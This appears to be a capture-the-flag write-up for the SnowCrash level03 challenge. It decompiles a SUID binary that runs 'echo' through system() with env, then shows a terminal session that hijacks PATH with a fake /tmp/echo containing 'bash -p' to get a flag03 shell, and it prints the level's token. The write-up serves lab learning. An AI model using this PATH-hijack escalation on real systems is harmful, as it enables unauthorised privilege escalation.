This level contains a SUID binary, that is owned by the `flag03` user.

In the decompiled source code of the binary *(using radare2's Ghidra pluing)*,  we see the binary simply fetching the `EUID` of the executable with [`geteuid()`](https://linux.die.net/man/2/geteuid), that `EUID` is the `UID` of the owner of the binary, and using [`setresuid()`](https://linux.die.net/man/2/setresuid) to set the `RUID` (and also `EUID`, `SUID`) to the fetched `EUID` we have, which is simply a mechanism to elevate privileges to another user. 

And right after that we can see the [`system()`](https://linux.die.net/man/3/system) being called on `"/usr/bin/env echo Exploit me"`, and *bingo* we have the `echo` command being invoked directly and thus we can hijack the `$PATH` env variable to replace it with what we want to execute.

```c
void sub.dbg.main_80484a4(void)

{
    uint uVar1;
    uint uVar2;
    
    //int main(int argc,char ** argv,char ** envp);
    uVar1 = sym.imp.getegid();
    uVar2 = sym.imp.geteuid();
    sym.imp.setresgid(uVar1,uVar1,uVar1);
    sym.imp.setresuid(uVar2,uVar2,uVar2);
    sym.imp.system("/usr/bin/env echo Exploit me");
    return;
}
```

the exploit is as follow:

```bash
level03@SnowCrash:~$ ls -lah
total 24K
dr-x------ 1 level03 level03  120 Mar  5  2016 .
d--x--x--x 1 root    users    340 Aug 30  2015 ..
-r-x------ 1 level03 level03  220 Apr  3  2012 .bash_logout
-r-x------ 1 level03 level03 3.5K Aug 30  2015 .bashrc
-rwsr-sr-x 1 flag03  level03 8.5K Mar  5  2016 level03
-r-x------ 1 level03 level03  675 Apr  3  2012 .profile
level03@SnowCrash:~$ file level03 
level03: setuid setgid ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked (uses shared libs), for GNU/Linux 2.6.24, BuildID[sha1]=0x3bee584f790153856e826e38544b9e80ac184b7b, not stripped
level03@SnowCrash:~$ ./level03 
Exploit me
level03@SnowCrash:~$ strings level03 | head -20
/lib/ld-linux.so.2
KT{K
__gmon_start__
libc.so.6
_IO_stdin_used
setresgid
setresuid
system
getegid
geteuid
__libc_start_main
GLIBC_2.0
PTRh
UWVS
[^_]
/usr/bin/env echo Exploit me
;*2$
GCC: (Ubuntu/Linaro 4.6.3-1ubuntu5) 4.6.3
/home/user/level03
/usr/include/i386-linux-gnu/bits
level03@SnowCrash:~$ echo "bash -p" > /tmp/echo && chmod a+x /tmp/echo
level03@SnowCrash:~$ ./level03 
Exploit me
level03@SnowCrash:~$ export PATH=/tmp:$PATH
level03@SnowCrash:~$ ./level03 
bash: /home/user/level03/.bashrc: Permission denied
flag03@SnowCrash:~$ whoami && id
flag03
uid=3003(flag03) gid=2003(level03) groups=3003(flag03),100(users),2003(level03)
flag03@SnowCrash:~$ getflag 
Check flag.Here is your token : qi0maab88jeaj46qoumi7maus
```

Following resources to understand what a `SUID` binary is, and what is the difference between `EUID`, `RUID` and `SUID`:

- [Article 1](https://medium.com/@emanuele.santini.88/a-deep-introduction-to-root-access-on-linux-part-1-the-suid-and-sgid-permissions-0f1203dd126c)
- [Article 2](https://stackoverflow.com/a/205146)
- [Article 3](https://www.redhat.com/en/blog/suid-sgid-sticky-bit)